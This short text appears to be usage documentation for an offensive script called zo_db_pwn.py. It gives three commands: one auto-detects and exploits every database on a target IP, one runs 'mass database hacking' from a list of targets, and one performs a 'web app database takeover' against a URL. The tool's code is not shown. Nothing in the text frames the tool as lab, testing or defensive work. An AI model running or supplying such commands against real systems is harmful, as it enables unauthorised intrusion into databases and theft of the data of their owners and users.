# Auto-detect and exploit all databases on target
python3 zo_db_pwn.py --auto 192.168.1.100

# Mass database hacking from target list
python3 zo_db_pwn.py --mass targets.txt

# Web app database takeover
python3 zo_db_pwn.py --web https://target.com